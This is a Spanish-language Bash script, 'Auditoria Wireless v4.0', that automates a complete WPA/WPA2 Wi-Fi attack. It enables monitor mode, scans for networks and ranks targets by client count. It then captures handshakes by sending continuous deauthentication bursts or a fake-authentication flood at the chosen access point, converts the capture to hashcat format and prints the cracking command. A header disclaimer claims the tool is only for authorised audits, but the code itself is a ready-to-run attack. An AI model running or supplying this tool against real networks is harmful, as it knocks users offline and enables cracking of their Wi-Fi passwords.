#!/bin/bash

# ══════════════════════════════════════════════════════════════
# Auditoria Wireless v4.0 - by BLEXS
# Herramienta para auditoría de redes PROPIAS o con PERMISO.
# El uso no autorizado es ILEGAL.
# ══════════════════════════════════════════════════════════════

# ── Verificar root ──
if [ "$EUID" -ne 0 ]; then
  echo -e "\033[0;31m⛔ Ejecuta como root: sudo $0\033[0m"
  exit 1
fi

# ── Colores base ──
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
WHITE='\033[1;37m'
BOLD='\033[1m'
DIM='\033[2m'
NC='\033[0m'

# ── Temas de color aleatorios ──
THEMES=("matrix" "cyber" "fire" "ocean" "phantom" "toxic")
CURRENT_THEME=${THEMES[$((RANDOM % ${#THEMES[@]}))]}

case $CURRENT_THEME in
  matrix)
    C1='\033[0;32m'   # verde
    C2='\033[1;32m'   # verde brillante
    C3='\033[0;36m'   # cyan
    THEME_NAME="🟢 Matrix"
    XTERM_FG="green"
    ;;
  cyber)
    C1='\033[0;36m'   # cyan
    C2='\033[1;36m'   # cyan brillante
    C3='\033[0;34m'   # azul
    THEME_NAME="🔵 Cyber"
    XTERM_FG="cyan"
    ;;
  fire)
    C1='\033[0;31m'   # rojo
    C2='\033[1;33m'   # amarillo
    C3='\033[0;33m'   # naranja
    THEME_NAME="🔴 Fire"
    XTERM_FG="red"
    ;;
  ocean)
    C1='\033[0;34m'   # azul
    C2='\033[0;36m'   # cyan
    C3='\033[1;34m'   # azul brillante
    THEME_NAME="🌊 Ocean"
    XTERM_FG="blue"
    ;;
  phantom)
    C1='\033[0;35m'   # magenta
    C2='\033[1;35m'   # magenta brillante
    C3='\033[0;37m'   # blanco
    THEME_NAME="👻 Phantom"
    XTERM_FG="magenta"
    ;;
  toxic)
    C1='\033[1;33m'   # amarillo
    C2='\033[0;32m'   # verde
    C3='\033[1;32m'   # verde brillante
    THEME_NAME="☢️  Toxic"
    XTERM_FG="yellow"
    ;;
esac

# ── Directorio temporal ──
TMP_DIR=$(mktemp -d)
if [ $? -ne 0 ]; then
  echo -e "${RED}❌ Error al crear directorio temporal.${NC}"
  exit 1
fi

# ── Variables globales ──
MONITOR_INTERFACE=""
INTERFACE=""
OUTPUT_DIR=""
BSSID=""
ESSID=""
CHANNEL=""

# ══════════════════════════════════════════════════════════════
# ══ FUNCIONES DE INTERFAZ
# ══════════════════════════════════════════════════════════════

matrix_rain() {
  local chars=("ﾊ" "ﾐ" "ﾋ" "ｰ" "ｳ" "ｼ" "ﾅ" "ﾓ" "ﾆ" "ｻ" "ﾜ" "ﾂ" "ｵ" "ﾘ" "ｱ" "ﾎ" "ﾃ" "ﾏ" "ｹ" "ﾒ" "ｴ" "ｶ" "ｷ" "ﾑ" "ﾕ" "ﾗ" "ｾ" "ﾈ" "ｽ" "ﾀ")
  local width=60
  local lines=4
  for ((l=0; l<lines; l++)); do
    local line="  "
    for ((c=0; c<width; c++)); do
      local rand=$((RANDOM % ${#chars[@]}))
      local color_rand=$((RANDOM % 3))
      if [ $color_rand -eq 0 ]; then
        line+="${C1}${chars[$rand]}${NC}"
      elif [ $color_rand -eq 1 ]; then
        line+="${DIM}${C2}${chars[$rand]}${NC}"
      else
        line+="${C3}${chars[$rand]}${NC}"
      fi
    done
    echo -e "$line"
  done
}

banner() {
  clear
  echo ""
  matrix_rain
  echo ""
  echo -e "  ${C2}${BOLD}👽⚡ A U D I T O R I A   W I R E L E S S  v4.0 ⚡👽${NC}"
  echo -e "  ${C3}📡 Auditoría Wi-Fi Avanzada${NC}"
  echo -e "  ${MAGENTA}🔥 Creador: BLEXS${NC}"
  echo -e "  ${DIM}${C1}Tema: ${THEME_NAME}${NC}"
  echo ""
  matrix_rain
  echo ""
}

separator() {
  echo -e "  ${C1}${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
}

section_title() {
  echo ""
  separator
  echo -e "  ${C2}${BOLD}$1${NC}"
  separator
  echo ""
}

info_msg() {
  echo -e "  ${C3}👽 $1${NC}"
}

ok_msg() {
  echo -e "  ${GREEN}✅ $1${NC}"
}

warn_msg() {
  echo -e "  ${YELLOW}⚠️  $1${NC}"
}

err_msg() {
  echo -e "  ${RED}❌ $1${NC}"
}

# ══════════════════════════════════════════════════════════════
# ══ LIMPIEZA
# ══════════════════════════════════════════════════════════════

cleanup() {
  echo ""
  separator
  echo -e "  ${RED}🛑 Iniciando limpieza...${NC}"
  separator

  if [[ -n "$MONITOR_INTERFACE" && -d "/sys/class/net/$MONITOR_INTERFACE" ]]; then
    airmon-ng stop "$MONITOR_INTERFACE" >/dev/null 2>&1
    ok_msg "Modo monitor desactivado en ${MONITOR_INTERFACE}"
  fi

  if [[ -n "$INTERFACE" ]]; then
    nmcli device set "${INTERFACE}" managed yes 2>/dev/null
    ok_msg "Interfaz ${INTERFACE} devuelta a NetworkManager"
  fi

  if [[ -n "$SUDO_USER" ]]; then
    sudo -u "$SUDO_USER" xhost -si:localuser:root >/dev/null 2>&1
  fi

  if [[ -d "$TMP_DIR" ]]; then
    rm -rf "$TMP_DIR"
    ok_msg "Archivos temporales eliminados 🧹"
  fi

  echo ""
  ok_msg "Limpieza completada 👽"
  separator
  stty sane
  exit 0
}
trap cleanup SIGINT SIGTERM

# ══════════════════════════════════════════════════════════════
# ══ DEPENDENCIAS
# ══════════════════════════════════════════════════════════════

check_dependencies() {
  section_title "⚙️  VERIFICANDO DEPENDENCIAS"

  local deps=(airmon-ng airodump-ng aireplay-ng iwconfig nmcli hcxpcapngtool realpath xterm awk grep sed aircrack-ng)
  local missing=()
  local total=${#deps[@]}
  local current=0

  for cmd in "${deps[@]}"; do
    current=$((current + 1))
    if command -v "$cmd" &>/dev/null; then
      echo -e "  ${GREEN}✓${NC} ${WHITE}${cmd}${NC} ${DIM}($current/$total)${NC}"
    else
      echo -e "  ${RED}✗${NC} ${WHITE}${cmd}${NC} ${RED}NO ENCONTRADO${NC}"
      missing+=("$cmd")
    fi
  done

  if [ ${#missing[@]} -gt 0 ]; then
    echo ""
    err_msg "Faltan dependencias: ${missing[*]}"
    err_msg "Instálalas antes de continuar."
    exit 1
  fi

  echo ""
  ok_msg "Todas las dependencias instaladas 👽🔥"
}

# ══════════════════════════════════════════════════════════════
# ══ SELECCIÓN DE INTERFAZ
# ══════════════════════════════════════════════════════════════

select_interface() {
  section_title "📶 SELECCIÓN DE INTERFAZ WI-FI"
  info_msg "Detectando interfaces Wi-Fi..."

  declare -a VALID_IFACES=()
  declare -a VALID_CHIPSETS=()
  declare -a VALID_TYPES=()

  while read -r IFACE; do
    [ -z "$IFACE" ] && continue
    DEVICE_PATH=$(realpath "/sys/class/net/$IFACE/device" 2>/dev/null)
    CHIPSET_INFO=$(airmon-ng 2>/dev/null | grep -i "$IFACE" | awk '{for(i=3;i<=NF;i++) printf "%s ", $i; print ""}')
    [ -z "$CHIPSET_INFO" ] && CHIPSET_INFO="Desconocido"

    if [[ "$DEVICE_PATH" == *"/usb"* ]]; then
      VALID_IFACES+=("$IFACE")
      VALID_CHIPSETS+=("$CHIPSET_INFO")
      VALID_TYPES+=("${GREEN}🔌 USB Externa${NC}")
    elif [[ "$DEVICE_PATH" == *"/pci"* ]]; then
      VALID_IFACES+=("$IFACE")
      VALID_CHIPSETS+=("$CHIPSET_INFO")
      VALID_TYPES+=("${YELLOW}🖥️  PCI Interna${NC}")
    else
      VALID_IFACES+=("$IFACE")
      VALID_CHIPSETS+=("$CHIPSET_INFO")
      VALID_TYPES+=("${DIM}❓ Otro${NC}")
    fi
  done < <(ls /sys/class/net 2>/dev/null | grep -E "^wlan")

  if [ ${#VALID_IFACES[@]} -eq 0 ]; then
    err_msg "No se encontró ninguna interfaz Wi-Fi (wlan)."
    exit 1
  fi

  echo ""
  echo -e "  ${WHITE}${BOLD}Interfaces disponibles:${NC}"
  separator
  printf "  ${WHITE}${BOLD}%-4s %-12s %-20s %s${NC}\n" "Nº" "Interfaz" "Tipo" "Chipset"
  separator

  for i in "${!VALID_IFACES[@]}"; do
    NUM=$((i + 1))
    printf "  ${C2}%-4s${NC} ${C3}%-12s${NC} %-20b %s\n" "[$NUM]" "${VALID_IFACES[$i]}" "${VALID_TYPES[$i]}" "${VALID_CHIPSETS[$i]}"
  done

  separator
  warn_msg "Usar interfaz interna (PCI) puede desconectarte de Internet."
  echo ""
  read -p "  ⚡ Selecciona el número de la interfaz: " IFACE_NUM
  INDEX=$((IFACE_NUM - 1))

  if ! [[ "$IFACE_NUM" =~ ^[0-9]+$ ]] || ! [[ -v "VALID_IFACES[$INDEX]" ]]; then
    err_msg "Selección inválida."
    exit 1
  fi

  INTERFACE=${VALID_IFACES[$INDEX]}
  echo ""
  info_msg "Desvinculando ${WHITE}${INTERFACE}${C3} de NetworkManager..."
  nmcli device set "${INTERFACE}" managed no 2>/dev/null

  info_msg "Activando modo monitor en ${WHITE}${INTERFACE}${C3}..."
  AIRMON_OUTPUT=$(airmon-ng start "${INTERFACE}" 2>&1)

  MONITOR_INTERFACE=$(echo "$AIRMON_OUTPUT" | grep -oP '\(monitor mode enabled on \K[^\)]+' | awk '{print $1}')

  if [[ -z "$MONITOR_INTERFACE" ]]; then
    if iwconfig "$INTERFACE" 2>/dev/null | grep -q "Mode:Monitor"; then
      MONITOR_INTERFACE="$INTERFACE"
    fi
  fi

  if [[ -z "$MONITOR_INTERFACE" ]]; then
    MONITOR_INTERFACE=$(iwconfig 2>/dev/null | grep "Mode:Monitor" | awk '{print $1}' | grep -E "(^mon[0-9]+|${INTERFACE}mon)$" | head -n 1)
  fi

  if [[ -z "$MONITOR_INTERFACE" ]]; then
    MONITOR_INTERFACE="${INTERFACE}mon"
  fi

  if ! iwconfig "$MONITOR_INTERFACE" 2>/dev/null | grep -q "Mode:Monitor"; then
    err_msg "Error al activar modo monitor en ${INTERFACE}"
    echo -e "  ${DIM}Salida de airmon-ng:${NC}"
    echo "$AIRMON_OUTPUT"
    nmcli device set "${INTERFACE}" managed yes 2>/dev/null
    exit 1
  fi

  ok_msg "Modo monitor activo en ${WHITE}${BOLD}${MONITOR_INTERFACE}${NC} 🚀👽"
}

# ══════════════════════════════════════════════════════════════
# ══ DIRECTORIO DE SALIDA (AUTO EN ESCRITORIO)
# ══════════════════════════════════════════════════════════════

select_output_dir() {
  section_title "📁 DIRECTORIO DE SALIDA"

  # Detectar el usuario real
  REAL_USER="${SUDO_USER:-$USER}"
  REAL_HOME=$(eval echo "~$REAL_USER")

  # Detectar si el escritorio es "Escritorio" o "Desktop"
  if [ -d "$REAL_HOME/Escritorio" ]; then
    DESKTOP_DIR="$REAL_HOME/Escritorio"
  elif [ -d "$REAL_HOME/Desktop" ]; then
    DESKTOP_DIR="$REAL_HOME/Desktop"
  else
    # Intentar con xdg-user-dir
    DESKTOP_DIR=$(sudo -u "$REAL_USER" xdg-user-dir DESKTOP 2>/dev/null)
    if [ -z "$DESKTOP_DIR" ] || [ ! -d "$DESKTOP_DIR" ]; then
      DESKTOP_DIR="$REAL_HOME/Desktop"
    fi
  fi

  OUTPUT_DIR="$DESKTOP_DIR/handshakes"
  mkdir -p "$OUTPUT_DIR"
  chown "$REAL_USER":"$REAL_USER" "$OUTPUT_DIR" 2>/dev/null

  ok_msg "Carpeta creada en el escritorio: ${WHITE}${BOLD}$OUTPUT_DIR${NC} 👽"
  info_msg "Todos los archivos finales se guardarán ahí."
}

# ══════════════════════════════════════════════════════════════
# ══ ESCANEO DE REDES (CONTROL MANUAL)
# ══════════════════════════════════════════════════════════════

scan_networks() {
  section_title "📡 ESCANEO DE REDES"

  echo -e "  🔥 ${WHITE}${BOLD}El escaneo se abrirá en una ventana xterm${NC}"
  echo -e "  👽 ${YELLOW}${BOLD}Presiona Ctrl+C en la ventana xterm cuando quieras detenerlo${NC}"
  echo -e "  ⚡ ${C3}TÚ controlas el tiempo. Tómate lo que necesites.${NC}"
  echo ""

  read -p "  🚀 Presiona ENTER para iniciar el escaneo... " _dummy

  if [ -z "$SUDO_USER" ] || [ -z "$DISPLAY" ]; then
    err_msg "Se requiere una sesión gráfica. Ejecuta con 'sudo' desde un terminal de usuario."
    cleanup
  fi

  sudo -u "$SUDO_USER" xhost +si:localuser:root >/dev/null 2>&1

  rm -f "$TMP_DIR"/scan-*.csv 2>/dev/null

  AIRODUMP_CMD="airodump-ng --band abg --write $TMP_DIR/scan --output-format csv $MONITOR_INTERFACE"

  info_msg "Escaneando... Cierra la ventana xterm o Ctrl+C para terminar."
  echo ""

  xterm -T "👽 Auditoria Wireless - Escaneo (Ctrl+C para detener)" \
        -fg "$XTERM_FG" -bg black -fa 'Monospace' -fs 11 \
        -geometry 120x35 \
        -e "bash -c '$AIRODUMP_CMD'" 2>/dev/null

  sleep 1

  SCAN_FILE=$(ls -t "$TMP_DIR"/scan-*.csv 2>/dev/null | head -n 1)

  if [ -z "$SCAN_FILE" ] || [ ! -s "$SCAN_FILE" ]; then
    err_msg "El escaneo no produjo resultados."
    warn_msg "Asegúrate de esperar suficiente tiempo antes de cerrar."
    read -p "  ¿Reintentar escaneo? (s/n): " RETRY
    if [ "$RETRY" = "s" ]; then
      scan_networks
      return
    fi
    cleanup
  fi

  ok_msg "Escaneo completado 📡🔥"
  info_msg "Archivo: ${DIM}$SCAN_FILE${NC}"
}

# ══════════════════════════════════════════════════════════════
# ══ SELECCIÓN DE RED OBJETIVO
# ══════════════════════════════════════════════════════════════

select_target() {
  section_title "🎯 SELECCIÓN DE RED OBJETIVO"

  SCAN_FILE=$(ls -t "$TMP_DIR"/scan-*.csv 2>/dev/null | head -n 1)

  grep ", WPA" "$SCAN_FILE" | grep -v "Station" > "$TMP_DIR/aps.csv"
  sed -n '/Station MAC/,$p' "$SCAN_FILE" > "$TMP_DIR/stations.csv"

  if [ ! -s "$TMP_DIR/aps.csv" ]; then
    err_msg "No se encontraron redes WPA/WPA2."
    cleanup
  fi

  local total_nets=$(wc -l < "$TMP_DIR/aps.csv")
  echo -e "  ${WHITE}${BOLD}Se encontraron ${GREEN}${total_nets}${WHITE} redes WPA/WPA2:${NC}"
  echo ""

  printf "  ${WHITE}${BOLD}%-4s %-19s %-25s %-6s %-10s${NC}\n" "Nº" "BSSID" "ESSID" "Canal" "Clientes"
  echo -e "  ${C1}$(printf '━%.0s' {1..68})${NC}"

  awk '
  BEGIN { FS=","; i=1; }
  FNR==NR {
      gsub(/^[ \t]+|[ \t]+$/, "", $6);
      if ($6 != "" && $6 != "(not associated)") { stations[$6]++; }
      next;
  }
  {
      gsub(/^[ \t]+|[ \t]+$/, "", $1);
      gsub(/^[ \t]+|[ \t]+$/, "", $4);
      gsub(/^[ \t]+|[ \t]+$/, "", $14);
      bssid = $1;
      essid = ($14 == "" ? "\033[2m<Oculto>\033[0m" : $14);
      channel = $4;
      count = stations[bssid] + 0;
      if (count >= 3) { color = "\033[0;32m"; icon = "🟢"; }
      else if (count >= 1) { color = "\033[1;33m"; icon = "🟡"; }
      else { color = "\033[0;31m"; icon = "🔴"; }
      printf "  %s%-4s %-19s %-25s %-6s %s%-10s\033[0m\n", color, "["i"]", bssid, essid, channel, icon, count;
      i++;
  }' "$TMP_DIR/stations.csv" "$TMP_DIR/aps.csv"

  echo -e "  ${C1}$(printf '━%.0s' {1..68})${NC}"
  echo -e "  ${DIM}🟢 3+ clientes (ideal)  🟡 1-2 clientes  🔴 Sin clientes${NC}"
  echo ""

  read -p "  🎯 Ingresa el número de la red objetivo: " TARGET_NUM

  if ! [[ "$TARGET_NUM" =~ ^[0-9]+$ ]] || [ "$TARGET_NUM" -lt 1 ] || [ "$TARGET_NUM" -gt "$total_nets" ]; then
    err_msg "Selección inválida."
    cleanup
  fi

  LINE=$(sed -n "${TARGET_NUM}p" "$TMP_DIR/aps.csv")
  BSSID=$(echo "$LINE" | awk -F',' '{print $1}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  ESSID=$(echo "$LINE" | awk -F',' '{print $14}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  CHANNEL=$(echo "$LINE" | awk -F',' '{print $4}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  [ -z "$ESSID" ] && ESSID="<Red Oculta>"

  if [ -z "$BSSID" ] || [ -z "$CHANNEL" ]; then
    err_msg "No se pudieron extraer datos de la red seleccionada."
    cleanup
  fi

  echo ""
  separator
  echo -e "  🎯 ${WHITE}${BOLD}OBJETIVO SELECCIONADO:${NC}"
  echo -e "  ${C3}  📶 Red:   ${WHITE}${BOLD}$ESSID${NC}"
  echo -e "  ${C3}  👽 BSSID: ${WHITE}$BSSID${NC}"
  echo -e "  ${C3}  ⚡ Canal: ${WHITE}$CHANNEL${NC}"
  separator
}

# ══════════════════════════════════════════════════════════════
# ══ CAPTURA DE HANDSHAKE (CONTROL MANUAL)
# ══════════════════════════════════════════════════════════════

capture_handshake() {
  section_title "🔒 CAPTURA DE HANDSHAKE"

  if [ -z "$SUDO_USER" ] || [ -z "$DISPLAY" ]; then
    err_msg "Se requiere sesión gráfica con 'sudo'."
    return 1
  fi

  sudo -u "$SUDO_USER" xhost +si:localuser:root >/dev/null 2>&1

  rm -f "$TMP_DIR"/handshake-*.cap 2>/dev/null

  AIRODUMP_CMD="airodump-ng --bssid $BSSID --channel $CHANNEL --write $TMP_DIR/handshake $MONITOR_INTERFACE"

  check_handshake() {
    local CAP_FILE=$(ls -t "$TMP_DIR"/handshake-*.cap 2>/dev/null | head -n 1)
    if [ -n "$CAP_FILE" ] && aircrack-ng "$CAP_FILE" 2>&1 | grep -q "1 handshake"; then
      echo ""
      echo -e "  ${GREEN}${BOLD}🔑👽 ¡¡HANDSHAKE CAPTURADO!! 👽🔑${NC}"
      echo -e "  ${C2}${BOLD}🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥${NC}"
      echo ""
      cp "$CAP_FILE" "$OUTPUT_DIR/"
      chown "$REAL_USER":"$REAL_USER" "$OUTPUT_DIR/$(basename "$CAP_FILE")" 2>/dev/null
      ok_msg "Guardado en: ${WHITE}${BOLD}$OUTPUT_DIR/$(basename "$CAP_FILE")${NC}"
      return 0
    else
      warn_msg "No se detectó handshake en este intento."
      return 1
    fi
  }

  # ─── MÉTODO 1: Desautenticación activa ───
  echo -e "  🔥 ${WHITE}${BOLD}MÉTODO 1: Desautenticación activa${NC}"
  echo ""
  echo -e "  ⚡ Se abrirán ${C2}${BOLD}2 ventanas xterm${NC}:"
  echo -e "    ${GREEN}1)${NC} 📡 Captura de paquetes (airodump-ng)"
  echo -e "    ${RED}2)${NC} 👽 Ráfaga de desautenticación (aireplay-ng)"
  echo ""
  echo -e "  ${YELLOW}${BOLD}⚡ TÚ controlas ambas ventanas.${NC}"
  echo -e "  ${YELLOW}Cuando veas 'WPA handshake' en la captura, cierra ambas con Ctrl+C.${NC}"
  echo ""
  read -p "  🚀 Presiona ENTER para lanzar el ataque... " _dummy

  xterm -T "👽 Auditoria Wireless - CAPTURA (Ctrl+C para detener)" \
        -fg "$XTERM_FG" -bg black -fa 'Monospace' -fs 11 \
        -geometry 120x30+0+0 \
        -e "bash -c '$AIRODUMP_CMD'" 2>/dev/null &
  AIRODUMP_PID=$!

  sleep 3

  DEAUTH_CMD="aireplay-ng --deauth 0 -a $BSSID $MONITOR_INTERFACE"
  xterm -T "👽 Auditoria Wireless - DEAUTH (Ctrl+C para detener)" \
        -fg red -bg black -fa 'Monospace' -fs 11 \
        -geometry 120x15+0+450 \
        -e "bash -c 'echo \"🔥 Enviando ráfagas de desautenticación a $ESSID...\"; echo \"👽 Presiona Ctrl+C cuando captures el handshake.\"; echo \"\"; $DEAUTH_CMD'" 2>/dev/null &
  DEAUTH_PID=$!

  echo ""
  info_msg "Ventanas de ataque abiertas. Esperando a que las cierres..."
  echo -e "  ${DIM}(Cuando veas 'WPA handshake: $BSSID' cierra ambas ventanas)${NC}"
  echo ""

  wait $AIRODUMP_PID 2>/dev/null

  kill $DEAUTH_PID 2>/dev/null
  wait $DEAUTH_PID 2>/dev/null

  sleep 1
  if check_handshake; then return 0; fi

  # ─── MÉTODO 2: DoS de autenticación ───
  echo ""
  echo -e "  ⚡ ${WHITE}${BOLD}MÉTODO 2: DoS de autenticación falsa${NC}"
  echo ""
  echo -e "  🛡️  Se abrirán 2 ventanas: captura + autenticación falsa"
  echo -e "  ${YELLOW}${BOLD}👽 Cierra cuando veas el handshake.${NC}"
  echo ""
  read -p "  ¿Intentar método 2? (s/n): " TRY_M2
  if [ "$TRY_M2" != "s" ]; then
    warn_msg "Método 2 omitido."
  else
    rm -f "$TMP_DIR"/handshake-*.cap 2>/dev/null

    xterm -T "👽 Auditoria Wireless - CAPTURA (Ctrl+C para detener)" \
          -fg "$XTERM_FG" -bg black -fa 'Monospace' -fs 11 \
          -geometry 120x30+0+0 \
          -e "bash -c '$AIRODUMP_CMD'" 2>/dev/null &
    AIRODUMP_PID=$!

    sleep 3

    FAKEAUTH_LOOP="while true; do aireplay-ng -1 0 -a $BSSID $MONITOR_INTERFACE; sleep 3; done"
    xterm -T "👽 Auditoria Wireless - FAKE AUTH (Ctrl+C para detener)" \
          -fg yellow -bg black -fa 'Monospace' -fs 11 \
          -geometry 120x15+0+450 \
          -e "bash -c 'echo \"🛡️ Enviando paquetes de autenticación falsa...\"; echo \"👽 Presiona Ctrl+C cuando captures el handshake.\"; echo \"\"; $FAKEAUTH_LOOP'" 2>/dev/null &
    FAKEAUTH_PID=$!

    info_msg "Ventanas abiertas. Esperando a que las cierres..."
    wait $AIRODUMP_PID 2>/dev/null
    kill $FAKEAUTH_PID 2>/dev/null
    wait $FAKEAUTH_PID 2>/dev/null

    sleep 1
    if check_handshake; then return 0; fi
  fi

  # ─── MÉTODO 3: Captura pasiva ───
  echo ""
  echo -e "  ⏱️  ${WHITE}${BOLD}MÉTODO 3: Captura pasiva${NC}"
  echo -e "  ${DIM}Sin ataque. Solo espera a que un cliente se reconecte.${NC}"
  echo ""
  read -p "  ¿Intentar captura pasiva? (s/n): " TRY_M3
  if [ "$TRY_M3" != "s" ]; then
    warn_msg "Método 3 omitido."
  else
    rm -f "$TMP_DIR"/handshake-*.cap 2>/dev/null

    xterm -T "👽 Auditoria Wireless - CAPTURA PASIVA (Ctrl+C para detener)" \
          -fg "$XTERM_FG" -bg black -fa 'Monospace' -fs 11 \
          -geometry 120x30 \
          -e "bash -c '$AIRODUMP_CMD'" 2>/dev/null

    sleep 1
    if check_handshake; then return 0; fi
  fi

  echo ""
  err_msg "No se capturó handshake con ningún método."
  warn_msg "Opciones: seleccionar otra red o reintentar."
  return 1
}

# ══════════════════════════════════════════════════════════════
# ══ CONVERSIÓN A HASHCAT
# ══════════════════════════════════════════════════════════════

convert_to_hashcat() {
  section_title "🔑 CONVERSIÓN A HASHCAT"

  read -p "  ¿Convertir handshake a formato Hashcat (.22000)? (s/n): " CONVERT
  if [ "$CONVERT" != "s" ]; then
    info_msg "Conversión omitida."
    return
  fi

  CAP_FILE=$(ls -t "$OUTPUT_DIR"/handshake-*.cap 2>/dev/null | head -n 1)
  if [ -z "$CAP_FILE" ]; then
    CAP_FILE=$(ls -t "$TMP_DIR"/handshake-*.cap 2>/dev/null | head -n 1)
  fi

  if [ -z "$CAP_FILE" ]; then
    err_msg "No se encontró archivo .cap"
    return
  fi

  hcxpcapngtool -o "$TMP_DIR/handshake.22000" "$CAP_FILE" >/dev/null 2>&1

  if [ -s "$TMP_DIR/handshake.22000" ]; then
    cp "$TMP_DIR/handshake.22000" "$OUTPUT_DIR/"
    chown "$REAL_USER":"$REAL_USER" "$OUTPUT_DIR/handshake.22000" 2>/dev/null
    ok_msg "Archivo Hashcat guardado: ${WHITE}${BOLD}$OUTPUT_DIR/handshake.22000${NC}"
    echo ""
    echo -e "  ${DIM}👽 Usa: hashcat -m 22000 $OUTPUT_DIR/handshake.22000 <wordlist>${NC}"
  else
    err_msg "Error en la conversión."
  fi
}

# ══════════════════════════════════════════════════════════════
# ══ FLUJO PRINCIPAL
# ══════════════════════════════════════════════════════════════

banner
check_dependencies
select_output_dir
select_interface
scan_networks

while true; do
  select_target
  if capture_handshake; then
    break
  fi
  echo ""
  read -p "  ¿Seleccionar otra red? (s/n): " RETRY_NET
  if [ "$RETRY_NET" != "s" ]; then
    warn_msg "Saliendo sin captura."
    cleanup
  fi
done

convert_to_hashcat

echo ""
matrix_rain
echo ""
echo -e "  ${C2}${BOLD}👽🔥⚡ PROCESO COMPLETADO ⚡🔥👽${NC}"
echo -e "  ${MAGENTA}${BOLD}Creador: BLEXS${NC}"
echo ""
matrix_rain
echo ""

cleanup
